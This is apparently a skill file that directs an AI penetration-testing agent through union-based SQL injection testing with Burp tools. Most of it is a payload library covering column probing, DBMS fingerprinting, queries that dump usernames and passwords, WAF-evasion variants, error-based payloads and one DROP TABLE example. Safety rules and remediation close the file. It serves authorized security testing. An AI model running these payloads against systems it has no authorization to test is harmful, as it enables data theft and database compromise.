---
skill: union-based-sql-injection
name: Union-Based SQL Injection Testing
version: 1.0.0
category: injection
severity: critical
owasp: [A03:2021]
cwe: [CWE-89]
tags: [vapt, injection, sqli, union]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents, url_encode]
inputs: [target, endpoints, parameter]
outputs: [findings.json, poc/, evidence/]
---

# Union-Based SQL Injection

## Purpose
Confirm SQL injection via `UNION SELECT` — the fastest SQLi technique
when the response reflects query results into the page.

## When to Use
- Endpoint reflects DB data (search results, product listings, articles).
- Error messages reveal column count or type mismatches.
- Union queries are accepted (no WAF/parametrised queries).

## Preconditions & Signals
- `ORDER BY N` changes response or errors.
- `UNION SELECT 1` produces a different response.
- Error messages like "The used SELECT statements have a different number
  of columns".
- Parameter is numeric (`id=1`) or quoted (`name='x'`).

## Agent Workflow
1. **Determine injection context**:
   - Numeric: `id=1` → `id=1 ORDER BY 1--` etc.
   - Single-quoted: `name=x'` → `name=x' ORDER BY 1--`.
   - Double-quoted: `name=x"` → `name=x" ORDER BY 1--`.
   - Parenthesised: `id=(1)` → `id=(1) ORDER BY 1--`.
2. **Determine column count**:
   - `ORDER BY 1--`, `ORDER BY 2--`, ..., until error or response change.
   - Or `UNION SELECT 1,2,3,...--` incrementing until no error.
3. **Determine data types**:
   - `UNION SELECT 'a',NULL,NULL--` (string + nulls).
   - `UNION SELECT NULL,123,NULL--` (numeric).
   - `UNION SELECT NULL,NULL,NOW()--` (function).
4. **Find reflection position** — which column appears in the response?
   Place markers (`'MARKER1'`, `'MARKER2'`, ...) and look for them.
5. **Extract data** — replace marker with `version()`, `user()`,
   `database()`, then table names, then columns, then data.
6. **Confirm** — extracted canary visible in response.
7. **Evidence** — request/response, extracted data, canary value.

## Payload Library

**Order by — column count**
```
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
' ORDER BY 10--
' ORDER BY 100--
```

**Order by — numeric context**
```
1 ORDER BY 1--
1 ORDER BY 2--
```

**Union null probe (column count)**
```
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT NULL,NULL,NULL,NULL--
' UNION SELECT NULL,NULL,NULL,NULL,NULL--
```

**Union with markers**
```
' UNION SELECT 'MARKER1',NULL,NULL--
' UNION SELECT NULL,'MARKER2',NULL--
' UNION SELECT NULL,NULL,'MARKER3'--
```

**Union with type probes**
```
' UNION SELECT 'a',NULL,NULL--
' UNION SELECT NULL,123,NULL--
' UNION SELECT NULL,NULL,NOW()--
' UNION SELECT NULL,NULL,@@version--
```

**Union — DBMS info**
```
' UNION SELECT version(),NULL,NULL--
' UNION SELECT user(),NULL,NULL--
' UNION SELECT database(),NULL,NULL--
' UNION SELECT @@version,NULL,NULL--
' UNION SELECT current_user,NULL,NULL--
' UNION SELECT sqlite_version(),NULL,NULL--
```

**Union — MySQL / MariaDB**
```
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT GROUP_CONCAT(username,0x3a,password),NULL FROM users--
' UNION SELECT CONCAT(username,':',password),NULL FROM users--
```

**Union — Postgres**
```
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT string_agg(usename,','),NULL FROM pg_user--
' UNION SELECT current_database(),NULL--
```

**Union — MSSQL**
```
' UNION SELECT name,NULL FROM sys.tables--
' UNION SELECT name,NULL FROM sys.columns WHERE object_id=OBJECT_ID('users')--
' UNION SELECT @@version,NULL--
' UNION SELECT db_name(),NULL--
' UNION SELECT system_user,NULL--
```

**Union — Oracle**
```
' UNION SELECT table_name,NULL FROM all_tables--
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS'--
' UNION SELECT banner,NULL FROM v$version--
' UNION SELECT user,NULL FROM dual--
```

**Union — SQLite**
```
' UNION SELECT name,NULL FROM sqlite_master--
' UNION SELECT sql,NULL FROM sqlite_master WHERE type='table'--
' UNION SELECT sqlite_version(),NULL--
```

**Union — avoid WAF via obfuscation**
```
' UNION/**/SELECT/**/1,2,3--
' UNION%0aSELECT%0a1,2,3--
' UNION(SELECT 1,2,3)--
' UNIunionON SELECT 1,2,3--
' uNiOn SeLeCt 1,2,3--
' UNION DISTINCT SELECT 1,2,3--
```

**Union — with ORDER BY injection**
```
' ORDER BY (SELECT NULL)--
' ORDER BY (SELECT 1)--
```

**Stacked queries (rare)**
```
'; SELECT version()--
'; DROP TABLE x--    # never execute destructive
```

**Error-based union (when UNION blocked)**
```
' AND 1=CONVERT(int,(SELECT @@version))--
' AND extractvalue(1,concat(0x7e,(SELECT @@version)))--
' AND updatexml(1,concat(0x7e,(SELECT @@version)),1)--
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| `ORDER BY N` errors at N+1 | Column count confirmed |
| `UNION SELECT NULL` accepted | Union injection confirmed |
| Marker appears in response | Reflection position confirmed |
| Extracted canary visible in response | Exploitation confirmed |

## False Positives
- WAF blocks union — try obfuscation.
- UNION accepted but response not rendered (still blind SQLi).
- Column count from error could be from another error.
- Response differs due to caching.

## Burp MCP Hooks
- `send_http1_request` for each probe.
- `get_proxy_history` for response diffing.
- `set_active_editor_contents` for Repeater workflow.
- `url_encode` for encoding payloads.

## Reporting
Endpoint, parameter, context, column count, reflection position,
extracted canary, DBMS, impact (full data disclosure), CVSS (critical).

## Remediation
- Parameterised queries.
- Least-privilege DB user.
- Suppress errors.
- WAF.

## Safety & Rules
- Authorized scope only.
- Extract only a canary (version, db, current user); do not dump full
  tables.
- Never run `DROP`/`DELETE`/`UPDATE`/`INSERT`.
- Stop at proof.
- Log every request.

## References
- OWASP: "SQL Injection"
- CWE-89
- PortSwigger: "Union attacks"